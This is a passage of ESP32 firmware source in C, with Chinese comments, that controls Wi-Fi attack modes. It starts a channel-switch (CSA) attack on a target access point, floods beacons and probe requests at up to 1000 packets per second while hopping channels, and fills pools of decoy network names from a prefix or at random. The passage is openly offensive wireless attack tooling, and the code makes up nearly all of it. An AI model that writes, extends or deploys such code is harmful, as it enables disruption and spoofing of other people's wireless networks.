    /* 不动 fixed_ch：调用方已经 div_atk_set_channel() 锁好目标 AP 的信道 */
    return start_mode(MODE_CSA);
}

void div_atk_csa_stop(void) { div_atk_stop_all(); }

bool div_atk_beacon_start(const char *const *ssids, int count, uint16_t pps)
{
    if (!ssids || count <= 0) return false;
    if (!S.inited && !div_atk_init()) return false;
    if (count > ATK_MAX_SSID) count = ATK_MAX_SSID;
    for (int i = 0; i < count; i++) {
        memset(S.ssid[i], 0, sizeof(S.ssid[i]));
        if (ssids[i]) strncpy(S.ssid[i], ssids[i], 32);
    }
    S.ssid_n = count;
    if (pps == 0) pps = 50;
    if (pps > 1000) pps = 1000;
    S.pps = pps;
    S.fixed_ch = 0;      /* 信标洪泛始终 1-13 轮询，别被上次 DEAUTH 的信道锁死 */
    return start_mode(MODE_BEACON);
}

void div_atk_beacon_stop(void) { div_atk_stop_all(); }

bool div_atk_probe_start(const char *const *ssids, int count, uint16_t pps)
{
    if (!ssids || count <= 0) return false;
    if (!S.inited && !div_atk_init()) return false;
    if (count > ATK_MAX_SSID) count = ATK_MAX_SSID;
    for (int i = 0; i < count; i++) {
        memset(S.ssid[i], 0, sizeof(S.ssid[i]));
        if (ssids[i]) strncpy(S.ssid[i], ssids[i], 32);
    }
    S.ssid_n = count;
    if (pps == 0) pps = 50;
    if (pps > 1000) pps = 1000;
    S.pps = pps;
    S.fixed_ch = 0;      /* 同样：探测洪泛自己跳频 */
    return start_mode(MODE_PROBE);
}

void div_atk_probe_stop(void) { div_atk_stop_all(); }

bool div_atk_probe_list_start(const char *const *ssids, int count,
                              uint16_t pps, uint8_t fixed_ch)
{
    if (!ssids || count <= 0) return false;
    if (!S.inited && !div_atk_init()) return false;
    if (count > ATK_MAX_SSID) count = ATK_MAX_SSID;

    for (int i = 0; i < count; i++) {
        memset(S.ssid[i], 0, sizeof(S.ssid[i]));
        if (ssids[i]) strncpy(S.ssid[i], ssids[i], 32);
    }
    S.ssid_n = count;

    if (pps == 0) pps = 400;
    if (pps > 1000) pps = 1000;
    S.pps = pps;
    S.fixed_ch = (fixed_ch > CH_MAX) ? 0 : fixed_ch;

    ESP_LOGW(TAG, "probe list: %d real ssids, %u pps, ch%s%u",
             count, (unsigned)S.pps,
             S.fixed_ch ? "" : "hop ",
             S.fixed_ch ? (unsigned)S.fixed_ch : (unsigned)CH_MAX);
    return start_mode(MODE_PROBE);
}

/* 按前缀铺满诱饵池。前缀为空就随机 8 位字母数字（像临时热点）。 */
static bool atk_fill_ssids(const char *prefix, int count)
{
    if (S.ssid == NULL || count <= 0) return false;
    if (count > ATK_MAX_SSID) count = ATK_MAX_SSID;

    size_t plen = (prefix != NULL) ? strlen(prefix) : 0;
    if (plen > 28) plen = 28;   /* 28 + "-NNN" 正好 32，SSID 硬上限 */

    for (int i = 0; i < count; i++) {
        char *dst = S.ssid[i];
        memset(dst, 0, 33);

        if (plen == 0) {
            for (int c = 0; c < 8; c++) {
                uint32_t r = esp_random() % 36u;
                dst[c] = (char)((r < 10) ? ('0' + r) : ('A' + (r - 10)));
            }
        } else {
            memcpy(dst, prefix, plen);
            int v = i + 1;
            char num[5];
            int k = 0;
            num[k++] = '-';
            if (v >= 100) num[k++] = (char)('0' + (v / 100) % 10);
            if (v >= 10)  num[k++] = (char)('0' + (v / 10) % 10);
            num[k++] = (char)('0' + (v % 10));
            memcpy(dst + plen, num, (size_t)k);
            dst[plen + k] = '\0';
        }
    }
    S.ssid_n = count;
    return true;
}

bool div_atk_flood_auto(bool beacon, const char *prefix, int count,
                        uint16_t pps, uint8_t fixed_ch)
{
    if (!S.inited && !div_atk_init()) return false;
    if (!atk_fill_ssids(prefix, count)) return false;

    if (pps == 0) pps = 400;
    if (pps > 1000) pps = 1000;
    S.pps = pps;
    S.fixed_ch = (fixed_ch > CH_MAX) ? 0 : fixed_ch;

    ESP_LOGW(TAG, "%s auto: %d ssids, '%s', %u pps, ch%s%u",
             beacon ? "beacon" : "probe", S.ssid_n,
             (prefix && prefix[0]) ? prefix : "<random>",
             (unsigned)S.pps,
             S.fixed_ch ? "" : "hop ",
             S.fixed_ch ? (unsigned)S.fixed_ch : (unsigned)CH_MAX);
    return start_mode(beacon ? MODE_BEACON : MODE_PROBE);
}
